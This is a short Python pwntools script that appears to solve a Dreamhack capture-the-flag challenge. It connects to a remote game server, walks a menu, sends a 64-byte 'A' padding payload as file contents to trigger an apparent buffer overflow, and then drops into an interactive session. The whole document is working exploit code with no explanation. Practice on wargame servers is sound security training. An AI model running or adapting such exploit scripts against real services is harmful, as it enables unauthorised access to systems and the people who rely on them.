from pwn import *
r = remote("host3.dreamhack.games", 23008)
context.log_level="debug"

payload = b"A"*64

r.sendlineafter(b"input : ", b"2")
r.sendlineafter(b"Enter file contents :", payload)
r.sendlineafter(b"input : ", b"1")
r.sendlineafter(b"input : ", b"3")
r.interactive()
